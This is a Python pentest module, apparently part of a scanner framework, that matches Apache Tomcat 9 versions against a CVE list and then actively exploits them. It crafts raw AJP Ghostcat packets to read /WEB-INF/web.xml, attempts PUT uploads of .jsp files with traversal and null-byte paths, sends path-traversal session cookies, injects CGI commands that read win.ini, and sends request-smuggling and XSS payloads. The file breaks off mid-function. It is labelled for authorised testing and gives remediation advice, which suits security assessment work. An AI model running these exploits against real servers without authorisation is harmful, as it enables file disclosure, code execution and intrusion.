"""
CVE Scanner & Active Exploiter for Apache Tomcat
─────────────────────────────────────────────────
Checks the identified Tomcat version against known CVEs
and actively tests for exploitable conditions.

Includes active tests for:
- CVE-2025-24813: PUT-based partial file upload → RCE
- CVE-2020-1938:  Ghostcat AJP file read/inclusion
- CVE-2020-9484:  Deserialization via FileStore
- CVE-2019-0232:  CGI Servlet RCE (Windows)
- Request Smuggling variants
- PUT file upload (DefaultServlet readonly=false)
- XSS in examples application

⚠️  Authorized Pentest Only.
"""

from typing import List, Optional, Dict, Tuple
import re
import socket
import struct
import requests

from .base import BaseScannerModule, Finding
from config import (
    RISK_CRITICAL,
    RISK_HIGH,
    RISK_MEDIUM,
    RISK_LOW,
    RISK_INFO,
    REQUEST_TIMEOUT,
    SOCKET_TIMEOUT,
    USER_AGENT,
)

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


# ── Known CVEs for Tomcat 9.0.x ──────────────────────────────────────────────
TOMCAT_9_CVES = [
    # ── CRITICAL ──────────────────────────────────────────────────────────
    {
        "cve": "CVE-2025-24813",
        "fixed": "9.0.99",
        "risk": RISK_CRITICAL,
        "title": "RCE via Partial PUT File Upload",
        "desc": (
            "Allows remote attackers to upload malicious JSP files via "
            "partial PUT requests and achieve remote code execution. "
            "ACTIVELY EXPLOITED IN THE WILD."
        ),
        "test": "test_cve_2025_24813",
    },
    {
        "cve": "CVE-2024-50379",
        "fixed": "9.0.98",
        "risk": RISK_CRITICAL,
        "title": "RCE via Partial PUT (case-insensitive FS)",
        "desc": (
            "On case-insensitive file systems, concurrent read/upload "
            "via partial PUT can bypass JSP compilation restrictions."
        ),
        "test": "test_cve_2025_24813",  # Same test approach
    },
    {
        "cve": "CVE-2024-52316",
        "fixed": "9.0.97",
        "risk": RISK_CRITICAL,
        "title": "Authentication Bypass via Jakarta Authentication",
        "desc": (
            "Custom ServerAuthContext that triggers exception "
            "can bypass authentication entirely."
        ),
    },
    {
        "cve": "CVE-2020-1938",
        "fixed": "9.0.31",
        "risk": RISK_CRITICAL,
        "title": "Ghostcat — AJP File Read/Inclusion RCE",
        "desc": (
            "AJP connector on port 8009 allows reading ANY file within "
            "webapps (including WEB-INF/web.xml, source code) and RCE "
            "if the application allows file uploads."
        ),
        "test": "test_cve_2020_1938_ghostcat",
    },
    # ── HIGH ──────────────────────────────────────────────────────────────
    {
        "cve": "CVE-2020-9484",
        "fixed": "9.0.35",
        "risk": RISK_HIGH,
        "title": "RCE via Deserialization (FileStore)",
        "desc": (
            "If PersistentManager uses FileStore, attacker can upload "
            "crafted session file and trigger RCE via deserialization."
        ),
        "test": "test_cve_2020_9484",
    },
    {
        "cve": "CVE-2019-0232",
        "fixed": "9.0.18",
        "risk": RISK_HIGH,
        "title": "CGI Servlet RCE (Windows)",
        "desc": (
            "On Windows, CGI Servlet with enableCmdLineArguments=true "
            "allows remote code execution via command injection."
        ),
        "test": "test_cve_2019_0232",
    },
    {
        "cve": "CVE-2021-25329",
        "fixed": "9.0.43",
        "risk": RISK_HIGH,
        "title": "RCE via Session Persistence Deserialization",
        "desc": (
            "Insecure deserialization through session persistence "
            "can lead to remote code execution."
        ),
    },
    {
        "cve": "CVE-2021-25122",
        "fixed": "9.0.43",
        "risk": RISK_HIGH,
        "title": "HTTP/2 Request Mixing Information Leak",
        "desc": "New HTTP/2 connections could contain response data from previous connections.",
    },
    {
        "cve": "CVE-2020-17527",
        "fixed": "9.0.41",
        "risk": RISK_HIGH,
        "title": "HTTP/2 Header Data Leak",
        "desc": "HTTP/2 headers could contain data from a previous request.",
    },
    {
        "cve": "CVE-2024-23672",
        "fixed": "9.0.86",
        "risk": RISK_HIGH,
        "title": "WebSocket DoS — Infinite Connection Keep-Alive",
        "desc": "Client can keep WebSocket connections alive indefinitely.",
    },
    {
        "cve": "CVE-2023-46589",
        "fixed": "9.0.83",
        "risk": RISK_HIGH,
        "title": "Request Smuggling via Malformed Trailer Headers",
        "desc": "Improper parsing of HTTP trailer headers allows request smuggling.",
        "test": "test_request_smuggling",
    },
    {
        "cve": "CVE-2023-45648",
        "fixed": "9.0.80",
        "risk": RISK_HIGH,
        "title": "Request Smuggling via Non-Compliant Trailer Headers",
        "desc": "Non-standard trailer headers enable request smuggling.",
    },
    {
        "cve": "CVE-2023-42795",
        "fixed": "9.0.80",
        "risk": RISK_HIGH,
        "title": "Information Leak via Object Recycling Error",
        "desc": "Incomplete object recycling may leak data between requests.",
    },
    {
        "cve": "CVE-2023-28709",
        "fixed": "9.0.74",
        "risk": RISK_HIGH,
        "title": "ReDoS in HTTP/2 Header Validation",
        "desc": "Malicious HTTP/2 headers trigger catastrophic regex backtracking.",
    },
    {
        "cve": "CVE-2023-24998",
        "fixed": "9.0.71",
        "risk": RISK_HIGH,
        "title": "DoS via Unlimited File Upload Parts",
        "desc": "Commons FileUpload does not limit number of parts.",
    },
    {
        "cve": "CVE-2022-23181",
        "fixed": "9.0.58",
        "risk": RISK_HIGH,
        "title": "Local Privilege Escalation via TOCTOU",
        "desc": "Race condition in FileStore session persistence.",
    },
    {
        "cve": "CVE-2021-42340",
        "fixed": "9.0.54",
        "risk": RISK_HIGH,
        "title": "DoS via WebSocket Connection Leak",
        "desc": "WebSocket memory leak leads to OutOfMemoryError.",
    },
    {
        "cve": "CVE-2021-41079",
        "fixed": "9.0.48",
        "risk": RISK_HIGH,
        "title": "TLS DoS — Infinite Loop in ClientHello",
        "desc": "Specific TLS packets cause infinite loop.",
    },
    # ── MEDIUM ────────────────────────────────────────────────────────────
    {
        "cve": "CVE-2024-21733",
        "fixed": "9.0.44",
        "risk": RISK_MEDIUM,
        "title": "Data Leak via Incomplete POST",
        "desc": "Incomplete POST requests expose data from previous requests.",
    },
    {
        "cve": "CVE-2023-41080",
        "fixed": "9.0.80",
        "risk": RISK_MEDIUM,
        "title": "Open Redirect in FORM Authentication",
        "desc": "URL manipulation redirects users to attacker-controlled sites.",
    },
    {
        "cve": "CVE-2022-45143",
        "fixed": "9.0.69",
        "risk": RISK_MEDIUM,
        "title": "JSON Injection in JsonErrorReportValve",
        "desc": "ErrorReportValve values not escaped for JSON output.",
    },
    {
        "cve": "CVE-2022-42252",
        "fixed": "9.0.68",
        "risk": RISK_MEDIUM,
        "title": "Request Smuggling via Invalid Content-Length",
        "desc": "Tomcat accepted requests with invalid Content-Length.",
    },
    {
        "cve": "CVE-2022-29885",
        "fixed": "9.0.63",
        "risk": RISK_MEDIUM,
        "title": "EncryptInterceptor DoS",
        "desc": "Limited protection against denial of service.",
    },
    {
        "cve": "CVE-2021-43980",
        "fixed": "9.0.55",
        "risk": RISK_MEDIUM,
        "title": "Information Disclosure via Concurrent Requests",
        "desc": "Http11Processor could expose data between client connections.",
    },
    {
        "cve": "CVE-2021-33037",
        "fixed": "9.0.48",
        "risk": RISK_MEDIUM,
        "title": "Request Smuggling via Transfer-Encoding",
        "desc": "Tomcat did not correctly parse Transfer-Encoding headers.",
    },
    {
        "cve": "CVE-2021-30640",
        "fixed": "9.0.48",
        "risk": RISK_MEDIUM,
        "title": "JNDI Realm Authentication Bypass",
        "desc": "Less common auth mechanisms could be manipulated.",
    },
    {
        "cve": "CVE-2021-24122",
        "fixed": "9.0.41",
        "risk": RISK_MEDIUM,
        "title": "Information Disclosure on Windows (URL Rewriting)",
        "desc": "File transfer to/from unexpected location on case-insensitive systems.",
    },
    {
        "cve": "CVE-2020-13943",
        "fixed": "9.0.40",
        "risk": RISK_MEDIUM,
        "title": "HTTP/2 Request Smuggling",
        "desc": "Specially crafted HTTP/2 sequence leads to request mixing.",
    },
    # ── LOW ───────────────────────────────────────────────────────────────
    {
        "cve": "CVE-2022-34305",
        "fixed": "9.0.64",
        "risk": RISK_LOW,
        "title": "XSS in Examples Web Application",
        "desc": "Cross-site scripting in examples web application.",
        "test": "test_xss_examples",
    },
]


class CVEScanner(BaseScannerModule):
    """
    Checks detected Tomcat version against known CVEs
    and actively tests for exploitable conditions.
    """

    name = "CVE Vulnerability Scanner"
    description = (
        "Checks the identified Tomcat version against 28+ known CVEs "
        "and actively tests for RCE, file upload, Ghostcat, and request smuggling."
    )

    def __init__(self, target: str, scheme: str = "https", detected_version: str = ""):
        super().__init__(target, scheme)
        self.detected_version = detected_version

    def run(self) -> List[Finding]:
        # Step 1: Detect version if not provided
        if not self.detected_version:
            print(f"    [~] No version pre-detected, trying to identify...")
            self.detected_version = self._detect_version()

        if not self.detected_version:
            self.add_finding(
                title="Could not determine Tomcat version",
                risk_level=RISK_INFO,
                description="Unable to detect Tomcat version for CVE analysis.",
                recommendation="Manually provide the version if known.",
            )
            return self.findings

        print(f"    [~] Detected version: {self.detected_version}")
        print(f"    [~] Checking against {len(TOMCAT_9_CVES)} known CVEs...")

        # Step 2: Check version against CVE database
        vulnerable_cves = self._check_cves()

        if vulnerable_cves:
            print(f"    [!] Found {len(vulnerable_cves)} applicable CVEs!")

            # Step 3: Active exploitation tests
            print(f"    [~] Running active exploitation tests...")

            print(f"      [→] Testing CVE-2025-24813: PUT File Upload RCE...")
            self.test_cve_2025_24813()

            print(f"      [→] Testing CVE-2020-1938: Ghostcat AJP...")
            self.test_cve_2020_1938_ghostcat()

            print(f"      [→] Testing CVE-2020-9484: Deserialization RCE...")
            self.test_cve_2020_9484()

            print(f"      [→] Testing CVE-2019-0232: CGI Servlet RCE...")
            self.test_cve_2019_0232()

            print(f"      [→] Testing Request Smuggling...")
            self.test_request_smuggling()

            print(f"      [→] Testing PUT upload on multiple paths...")
            self.test_put_upload_advanced()

            print(f"      [→] Testing XSS in examples...")
            self.test_xss_examples()

        else:
            self.add_finding(
                title=f"Tomcat {self.detected_version} — no known CVEs matched",
                risk_level=RISK_INFO,
                description=f"Version {self.detected_version} was not matched to known CVEs.",
                recommendation="Keep Tomcat updated to the latest version.",
            )

        return self.findings

    # ═══════════════════════════════════════════════════════════════════════
    #  Version detection
    # ═══════════════════════════════════════════════════════════════════════

    def _detect_version(self) -> str:
        """Try to detect Tomcat version from error pages and headers."""
        for base in [self.base_url, f"http://{self.target}", f"https://{self.target}"]:
            url = f"{base}/NONEXISTENT_PATH_VERSION_CHECK_{id(self)}"
            try:
                resp = requests.get(
                    url, headers={"User-Agent": USER_AGENT},
                    timeout=REQUEST_TIMEOUT, verify=False, allow_redirects=False,
                )
                match = re.search(r"Apache Tomcat/([\d.]+)", resp.text, re.I)
                if match:
                    return match.group(1)
                server = resp.headers.get("Server", "")
                match = re.search(r"(?:Apache[- ])?(?:Tomcat|Coyote)/([\d.]+)", server, re.I)
                if match:
                    return match.group(1)
            except requests.exceptions.RequestException:
                continue
        return ""

    # ═══════════════════════════════════════════════════════════════════════
    #  CVE database check
    # ═══════════════════════════════════════════════════════════════════════

    def _check_cves(self) -> List[Dict]:
        """Check detected version against CVE database."""
        vulnerable = []
        version_tuple = self._version_tuple(self.detected_version)

        for cve_info in TOMCAT_9_CVES:
            fixed_tuple = self._version_tuple(cve_info["fixed"])
            if version_tuple < fixed_tuple:
                vulnerable.append(cve_info)
                self.add_finding(
                    title=f"[{cve_info['cve']}] {cve_info['title']}",
                    risk_level=cve_info["risk"],
                    description=(
                        f"Tomcat {self.detected_version} is vulnerable to "
                        f"{cve_info['cve']}: {cve_info['desc']} "
                        f"(Fixed in {cve_info['fixed']})"
                    ),
                    detail=(
                        f"CVE: {cve_info['cve']}\n"
                        f"Detected Version: {self.detected_version}\n"
                        f"Fixed In: {cve_info['fixed']}\n"
                        f"Risk: {cve_info['risk']}\n"
                        f"Description: {cve_info['desc']}"
                    ),
                    recommendation=(
                        f"Upgrade Tomcat to version {cve_info['fixed']} or later."
                    ),
                    evidence={
                        "cve": cve_info["cve"],
                        "detected_version": self.detected_version,
                        "fixed_in": cve_info["fixed"],
                    },
                )

        return vulnerable

    # ═══════════════════════════════════════════════════════════════════════
    #  CVE-2025-24813: PUT-based Partial File Upload → RCE
    # ═══════════════════════════════════════════════════════════════════════

    def test_cve_2025_24813(self) -> None:
        """
        Test for CVE-2025-24813 — Partial PUT file upload.
        Tries to upload a harmless marker file using PUT with
        Content-Range header (partial upload technique).
        """
        test_content = "PENTEST_CVE_2025_24813_MARKER"
        test_paths = [
            # Standard PUT paths
            "/pentest_marker.txt",
            "/pentest_marker.jsp",
            # Partial PUT technique (the actual CVE technique)
            "/.pentest_marker.txt",
            "/pentest_marker.txt/",
        ]

        for base in self._get_base_urls():
            for path in test_paths:
                url = f"{base}{path}"

                # Test 1: Standard PUT
                try:
                    resp = requests.put(
                        url,
                        headers={
                            "User-Agent": USER_AGENT,
                            "Content-Type": "text/plain",
                        },
                        data=test_content,
                        timeout=REQUEST_TIMEOUT,
                        verify=False,
                    )
                    if resp.status_code in (200, 201, 204):
                        # Verify the file was actually created
                        verify = requests.get(
                            url, headers={"User-Agent": USER_AGENT},
                            timeout=REQUEST_TIMEOUT, verify=False,
                        )
                        if verify.status_code == 200 and test_content in verify.text:
                            self.add_finding(
                                title=f"🚨🚨 CVE-2025-24813: PUT FILE UPLOAD CONFIRMED at {path}",
                                risk_level=RISK_CRITICAL,
                                description=(
                                    f"Successfully uploaded a file via PUT to {url}. "
                                    "This confirms CVE-2025-24813. An attacker can upload "
                                    "a JSP webshell to achieve full RCE."
                                ),
                                detail=(
                                    f"Upload URL: {url}\n"
                                    f"PUT Status: {resp.status_code}\n"
                                    f"Verify Status: {verify.status_code}\n"
                                    f"Content confirmed: Yes\n"
                                    f"Server: {resp.headers.get('Server', 'N/A')}"
                                ),
                                recommendation=(
                                    "IMMEDIATE ACTION: Upgrade Tomcat to 9.0.99+. "
                                    "Set readonly=true on DefaultServlet. "
                                    "Block PUT method at the reverse proxy level."
                                ),
                                evidence={
                                    "url": url, "put_status": resp.status_code,
                                    "verify_status": verify.status_code,
                                    "file_created": True,
                                },
                            )
                            return  # Critical finding, stop
                        else:
                            self.add_finding(
                                title=f"PUT accepted but file not verified at {path}",
                                risk_level=RISK_HIGH,
                                description=(
                                    f"PUT request returned {resp.status_code} at {url} "
                                    "but the file could not be verified."
                                ),
                                detail=f"URL: {url}\nPUT Status: {resp.status_code}",
                                recommendation="Investigate PUT handling on the server.",
                                evidence={"url": url, "status": resp.status_code},
                            )
                except requests.exceptions.RequestException:
                    pass

                # Test 2: Partial PUT with Content-Range (CVE technique)
                try:
                    resp = requests.put(
                        url,
                        headers={
                            "User-Agent": USER_AGENT,
                            "Content-Type": "text/plain",
                            "Content-Range": f"bytes 0-{len(test_content)-1}/{len(test_content)}",
                        },
                        data=test_content,
                        timeout=REQUEST_TIMEOUT,
                        verify=False,
                    )
                    if resp.status_code in (200, 201, 204, 206):
                        self.add_finding(
                            title=f"⚠️ Partial PUT accepted at {path} (CVE-2025-24813 vector)",
                            risk_level=RISK_HIGH,
                            description=(
                                f"Server accepted partial PUT with Content-Range at {url}. "
                                "This is the exact attack vector for CVE-2025-24813."
                            ),
                            detail=(
                                f"URL: {url}\n"
                                f"Status: {resp.status_code}\n"
                                f"Content-Range header was accepted"
                            ),
                            recommendation="Upgrade Tomcat immediately and disable PUT.",
                            evidence={"url": url, "status": resp.status_code},
                        )
                except requests.exceptions.RequestException:
                    pass

    # ═══════════════════════════════════════════════════════════════════════
    #  CVE-2020-1938: Ghostcat — AJP File Read/Inclusion
    # ═══════════════════════════════════════════════════════════════════════

    def test_cve_2020_1938_ghostcat(self) -> None:
        """
        Test for Ghostcat vulnerability by checking if AJP port is open
        and attempting to send an AJP FORWARD request to read /WEB-INF/web.xml.
        """
        ajp_port = 8009
        host = self.target

        # Step 1: Check if AJP port is open
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(SOCKET_TIMEOUT)
            result = sock.connect_ex((host, ajp_port))
            sock.close()

            if result != 0:
                self.add_finding(
                    title="Ghostcat (CVE-2020-1938): AJP port 8009 is closed",
                    risk_level=RISK_INFO,
                    description="AJP port 8009 is not accessible. Ghostcat attack not possible via external network.",
                    recommendation="Ensure AJP remains disabled or bound to localhost.",
                )
                return
        except Exception:
            return

        # Step 2: AJP port is OPEN — this is already critical
        self.add_finding(
            title="🚨 Ghostcat (CVE-2020-1938): AJP port 8009 is OPEN!",
            risk_level=RISK_CRITICAL,
            description=(
                f"AJP connector on {host}:8009 is externally accessible. "
                "This enables the Ghostcat attack (CVE-2020-1938) which can "
                "read ANY file within webapps including WEB-INF/web.xml, "
                "source code, and configuration files. If the application "
                "allows file uploads, this enables full RCE."
            ),
            detail=(
                f"Host: {host}\n"
                f"Port: 8009\n"
                f"Status: OPEN\n"
                f"Attack: AJP FORWARD request to read internal files"
            ),
            recommendation=(
                "IMMEDIATE ACTION: Disable the AJP connector in server.xml "
                "or bind it to 127.0.0.1. Add the 'secret' attribute "
                "to the AJP connector. Upgrade to Tomcat 9.0.31+."
            ),
            evidence={
                "host": host, "port": ajp_port, "status": "OPEN",
            },
        )

        # Step 3: Attempt AJP FORWARD request to read web.xml
        try:
            self._attempt_ajp_read(host, ajp_port)
        except Exception as e:
            self.add_finding(
                title="Ghostcat: AJP read attempt encountered error",
                risk_level=RISK_HIGH,
                description=f"AJP port is open but read attempt failed: {e}",
                detail=f"Error: {e}",
                recommendation="AJP port is still open and should be secured.",
                evidence={"error": str(e)},
            )

    def _attempt_ajp_read(self, host: str, port: int) -> None:
        """Send a minimal AJP FORWARD request to try reading /WEB-INF/web.xml."""
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(SOCKET_TIMEOUT)

        try:
            sock.connect((host, port))

            # Build AJP FORWARD request for /WEB-INF/web.xml
            # This is a simplified AJP13 packet
            target_file = "/WEB-INF/web.xml"

            # AJP13 prefix code for FORWARD = 2
            # Method GET = 2
            method = 2
            protocol = "HTTP/1.1"
            req_uri = "/"
            remote_addr = "127.0.0.1"
            remote_host = "127.0.0.1"
            server_name = host
            server_port = 80

            # Build attributes
            # Attribute 14 = javax.servlet.include.request_uri
            # Attribute 15 = javax.servlet.include.servlet_path
            attributes = b""

            # Attribute: javax.servlet.include.request_uri (code 0x0E)
            attr_name = "javax.servlet.include.request_uri"
            attributes += b"\x0E"  # generic attribute
            attributes += self._ajp_string(attr_name)
            attributes += self._ajp_string(target_file)

            # Attribute: javax.servlet.include.servlet_path
            attr_name2 = "javax.servlet.include.servlet_path"
            attributes += b"\x0E"
            attributes += self._ajp_string(attr_name2)
            attributes += self._ajp_string(target_file)

            # End of attributes
            attributes += b"\xFF"

            # Build data portion
            data = b""
            data += b"\x02"  # prefix_code = FORWARD
            data += struct.pack(">B", method)  # method = GET
            data += self._ajp_string(protocol)
            data += self._ajp_string(req_uri)
            data += self._ajp_string(remote_addr)
            data += self._ajp_string(remote_host)
            data += self._ajp_string(server_name)
            data += struct.pack(">H", server_port)
            data += b"\x00"  # is_ssl = false

            # Headers count = 1 (Host header)
            data += struct.pack(">H", 1)
            # Host header (code 0xA00B)
            data += b"\xA0\x0B"
            data += self._ajp_string(server_name)

            # Attributes
            data += attributes

            # Wrap in AJP packet: magic (0x1234) + length + data
            packet = b"\x12\x34" + struct.pack(">H", len(data)) + data

            sock.send(packet)

            # Read response
            response_data = b""
            try:
                while True:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    response_data += chunk
                    if len(response_data) > 10000:
                        break
            except socket.timeout:
                pass

            if response_data:
                # Try to decode any readable text
                try:
                    text = response_data.decode("utf-8", errors="replace")
                except Exception:
                    text = str(response_data)

                # Check if we got web.xml content
                if any(marker in text.lower() for marker in [
                    "web-app", "servlet", "<?xml", "web.xml",
                    "filter", "listener", "session-config",
                ]):
                    self.add_finding(
                        title="🚨🚨🚨 GHOSTCAT CONFIRMED: /WEB-INF/web.xml READ SUCCESSFUL",
                        risk_level=RISK_CRITICAL,
                        description=(
                            "Successfully read /WEB-INF/web.xml via AJP Ghostcat attack! "
                            "This confirms full file read capability. An attacker can "
                            "read any file within the webapp, including source code "
                            "and configuration."
                        ),
                        detail=(
                            f"Host: {host}:{port}\n"
                            f"File Read: /WEB-INF/web.xml\n"
                            f"Response Length: {len(response_data)} bytes\n"
                            f"Content Preview:\n{text[:500]}"
                        ),
                        recommendation=(
                            "CRITICAL: Disable AJP connector immediately. "
                            "This is an actively exploitable vulnerability."
                        ),
                        evidence={
                            "host": host, "port": port,
                            "file_read": "/WEB-INF/web.xml",
                            "response_preview": text[:1000],
                        },
                    )
                elif len(response_data) > 20:
                    self.add_finding(
                        title="Ghostcat: AJP responded to FORWARD request",
                        risk_level=RISK_HIGH,
                        description=(
                            f"AJP connector responded with {len(response_data)} bytes. "
                            "The connector is processing external AJP requests."
                        ),
                        detail=f"Response length: {len(response_data)} bytes",
                        recommendation="Disable or secure the AJP connector.",
                        evidence={
                            "response_length": len(response_data),
                        },
                    )

        except Exception as e:
            raise e
        finally:
            sock.close()

    def _ajp_string(self, s: str) -> bytes:
        """Encode a string in AJP format: 2-byte length + string + null."""
        encoded = s.encode("utf-8")
        return struct.pack(">H", len(encoded)) + encoded + b"\x00"

    # ═══════════════════════════════════════════════════════════════════════
    #  CVE-2020-9484: Deserialization via FileStore
    # ═══════════════════════════════════════════════════════════════════════

    def test_cve_2020_9484(self) -> None:
        """
        Test for CVE-2020-9484 by sending a crafted JSESSIONID
        with path traversal to trigger FileStore deserialization.
        """
        # The attack requires sending a session cookie with path traversal
        payloads = [
            "../../../../tmp/pentest_session.session",
            "../../../../../../tmp/pentest",
            "../../../tmp/.pentest",
        ]

        for base in self._get_base_urls():
            url = f"{base}/"
            for payload in payloads:
                try:
                    resp = requests.get(
                        url,
                        headers={"User-Agent": USER_AGENT},
                        cookies={"JSESSIONID": payload},
                        timeout=REQUEST_TIMEOUT,
                        verify=False,
                        allow_redirects=False,
                    )
                    # If server returns 500, it might be trying to deserialize
                    if resp.status_code == 500:
                        body = resp.text.lower()
                        if any(kw in body for kw in [
                            "filenotfoundexception", "deserializ",
                            "objectinputstream", "classnotfound",
                            "java.io", "filestore",
                        ]):
                            self.add_finding(
                                title="🚨 CVE-2020-9484: FileStore deserialization triggered!",
                                risk_level=RISK_CRITICAL,
                                description=(
                                    "Server attempted to deserialize a session file "
                                    "via path traversal in JSESSIONID cookie. "
                                    "With a crafted payload file on the server, "
                                    "this enables remote code execution."
                                ),
                                detail=(
                                    f"URL: {url}\n"
                                    f"JSESSIONID: {payload}\n"
                                    f"Status: 500\n"
                                    f"Error indicates FileStore deserialization attempt"
                                ),
                                recommendation=(
                                    "Upgrade Tomcat to 9.0.35+. Do not use FileStore "
                                    "for session persistence. Validate session IDs."
                                ),
                                evidence={
                                    "url": url, "payload": payload,
                                    "status": 500,
                                    "error_preview": resp.text[:500],
                                },
                            )
                            return

                except requests.exceptions.RequestException:
                    pass

    # ═══════════════════════════════════════════════════════════════════════
    #  CVE-2019-0232: CGI Servlet RCE (Windows)
    # ═══════════════════════════════════════════════════════════════════════

    def test_cve_2019_0232(self) -> None:
        """
        Test for CVE-2019-0232 by probing common CGI paths
        and attempting command injection.
        """
        cgi_paths = [
            "/cgi-bin/",
            "/cgi/",
            "/cgi-bin/test.bat",
            "/cgi-bin/test.cmd",
            "/cgi-bin/cmd.exe",
        ]

        # Command injection payloads (harmless — just echo a marker)
        injection_params = [
            "?&dir",
            "?&echo+PENTEST_CGI_RCE",
            "?&type+C:\\windows\\win.ini",
        ]

        for base in self._get_base_urls():
            for cgi_path in cgi_paths:
                url = f"{base}{cgi_path}"
                try:
                    resp = requests.get(
                        url, headers={"User-Agent": USER_AGENT},
                        timeout=REQUEST_TIMEOUT, verify=False,
                    )
                    if resp.status_code == 200:
                        # CGI endpoint exists! Try injection
                        for param in injection_params:
                            inject_url = f"{url}{param}"
                            try:
                                inject_resp = requests.get(
                                    inject_url,
                                    headers={"User-Agent": USER_AGENT},
                                    timeout=REQUEST_TIMEOUT,
                                    verify=False,
                                )
                                body = inject_resp.text
                                if any(marker in body for marker in [
                                    "PENTEST_CGI_RCE", "Volume Serial",
                                    "Directory of", "[fonts]", "; for 16-bit",
                                ]):
                                    self.add_finding(
                                        title=f"🚨🚨 CVE-2019-0232: CGI RCE CONFIRMED at {cgi_path}",
                                        risk_level=RISK_CRITICAL,
                                        description=(
                                            f"Command injection via CGI Servlet at {inject_url}. "
                                            "Full remote code execution is possible."
                                        ),
                                        detail=(
                                            f"URL: {inject_url}\n"
                                            f"Status: {inject_resp.status_code}\n"
                                            f"Output preview:\n{body[:500]}"
                                        ),
                                        recommendation=(
                                            "Disable CGI Servlet immediately. Set "
                                            "enableCmdLineArguments=false in web.xml."
                                        ),
                                        evidence={
                                            "url": inject_url,
                                            "output": body[:1000],
                                        },
                                    )
                                    return
                            except requests.exceptions.RequestException:
                                pass

                        # CGI exists but injection failed
                        self.add_finding(
                            title=f"CGI endpoint found at {cgi_path}",
                            risk_level=RISK_MEDIUM,
                            description=f"CGI endpoint exists at {cgi_path} (HTTP 200).",
                            detail=f"URL: {url}\nStatus: {resp.status_code}",
                            recommendation="Disable CGI Servlet if not needed.",
                            evidence={"url": url},
                        )
                except requests.exceptions.RequestException:
                    pass

    # ═══════════════════════════════════════════════════════════════════════
    #  Request Smuggling tests
    # ═══════════════════════════════════════════════════════════════════════

    def test_request_smuggling(self) -> None:
        """Test for various HTTP Request Smuggling conditions."""
        url = f"{self.base_url}/"

        # Test 1: Conflicting Transfer-Encoding
        try:
            resp = requests.post(
                url,
                headers={
                    "User-Agent": USER_AGENT,
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Transfer-Encoding": "chunked, identity",
                },
                data="0\r\n\r\n",
                timeout=REQUEST_TIMEOUT,
                verify=False,
            )
            if resp.status_code not in (400, 501):
                self.add_finding(
                    title="Request Smuggling: Conflicting Transfer-Encoding accepted",
                    risk_level=RISK_HIGH,
                    description=(
                        "Server accepted conflicting Transfer-Encoding headers. "
                        "This may enable HTTP Request Smuggling attacks."
                    ),
                    detail=f"Status: {resp.status_code} (expected 400)",
                    recommendation="Upgrade Tomcat and configure proxy to normalize headers.",
                    evidence={"status": resp.status_code},
                )
        except requests.exceptions.RequestException:
            pass

        # Test 2: Invalid Content-Length
        try:
            resp = requests.post(
                url,
                headers={
                    "User-Agent": USER_AGENT,
                    "Content-Length": "abc",
                },
                data="test",
                timeout=REQUEST_TIMEOUT,
                verify=False,
            )
            if resp.status_code not in (400, 411):
                self.add_finding(
                    title="Request Smuggling: Invalid Content-Length accepted",
                    risk_level=RISK_MEDIUM,
                    description="Server accepted a request with invalid Content-Length header.",
                    detail=f"Status: {resp.status_code}",
                    recommendation="Upgrade Tomcat to fix Content-Length parsing.",
                    evidence={"status": resp.status_code},
                )
        except requests.exceptions.RequestException:
            pass

    # ═══════════════════════════════════════════════════════════════════════
    #  PUT upload — advanced paths
    # ═══════════════════════════════════════════════════════════════════════

    def test_put_upload_advanced(self) -> None:
        """Test PUT file upload across multiple paths and techniques."""
        test_content = "PENTEST_PUT_MARKER"
        paths = [
            "/pentest_test.txt",
            "/pentest_test.jsp",
            "/pentest_test.jsp/",
            "/pentest_test.jsp%00.txt",
            "/pentest_test.jspx",
            "/pentest_test.war",
            "/../pentest_test.txt",
            "/..;/pentest_test.txt",
            "/examples/pentest_test.txt",
            "/docs/pentest_test.txt",
        ]

        for base in self._get_base_urls():
            for path in paths:
                url = f"{base}{path}"
                try:
                    resp = requests.put(
                        url,
                        headers={"User-Agent": USER_AGENT, "Content-Type": "text/plain"},
                        data=test_content,
                        timeout=REQUEST_TIMEOUT,
                        verify=False,
                    )
                    if resp.status_code in (200, 201, 204):
                        self.add_finding(
                            title=f"🚨 PUT upload accepted: {path}",
                            risk_level=RISK_CRITICAL,
                            description=f"PUT request accepted at {url}.",
                            detail=f"URL: {url}\nStatus: {resp.status_code}",
                            recommendation="Disable PUT. Set readonly=true on DefaultServlet.",
                            evidence={"url": url, "status": resp.status_code},
                        )
                        return
                except requests.exceptions.RequestException:
                    pass

    # ═══════════════════════════════════════════════════════════════════════
    #  XSS in examples application
    # ═══════════════════════════════════════════════════════════════════════

    def test_xss_examples(self) -> None:
        """Test for reflected XSS in various example servlets."""
        xss_payload = '<script>alert("XSS")</script>'
        xss_urls = [
            f"/examples/jsp/snp/snoop.jsp?test={xss_payload}",
            f"/examples/servlets/servlet/RequestParamExample?test={xss_payload}",
            f"/examples/servlets/servlet/CookieExample?cookiename={xss_payload}",
            f"/examples/jsp/security/protected/index.jsp?role={xss_payload}",
        ]

        for base in self._get_base_urls():
            for path in xss_urls:
                url = f"{base}{path}"
                try:
                    resp = requests.get(
                        url, headers={"User-Agent": USER_AGENT},
                        timeout=REQUEST_TIMEOUT, verify=False,
                    )
                    if resp.status_code == 200 and xss_payload in resp.text:
                        self.add_finding(
                            title=f"XSS confirmed in examples: {path.split('?')[0]}",
                            risk_level=RISK_MEDIUM,
                            description="Reflected XSS confirmed in examples web application.",
                            detail=f"URL: {url}\nPayload reflected in response.",
                            recommendation="Remove /examples/ directory entirely.",
                            evidence={"url": url, "xss_reflected": True},
                        )
                        break  # One finding is enough per base
                except requests.exceptions.RequestException:
                    pass

    # ═══════════════════════════════════════════════════════════════════════
    #  Utilities
    # ═══════════════════════════════════════════════════════════════════════

    def _get_base_urls(self) -> List[str]:
        """Return base URLs to test."""
        urls = [self.base_url]
        import socket as sock_mod
        for port, proto in [(8080, "http"), (8443, "https"), (443, "https"), (80, "http")]:
            try:
                s = sock_mod.socket(sock_mod.AF_INET, sock_mod.SOCK_STREAM)
                s.settimeout(3)
                if s.connect_ex((self.target, port)) == 0:
                    url = f"{proto}://{self.target}:{port}"
                    if url not in urls:
                        urls.append(url)
                s.close()
            except Exception:
                pass
        return urls

    @staticmethod
    def _version_tuple(version_str: str):
        try:
            return tuple(int(x) for x in version_str.split("."))
        except (ValueError, AttributeError):
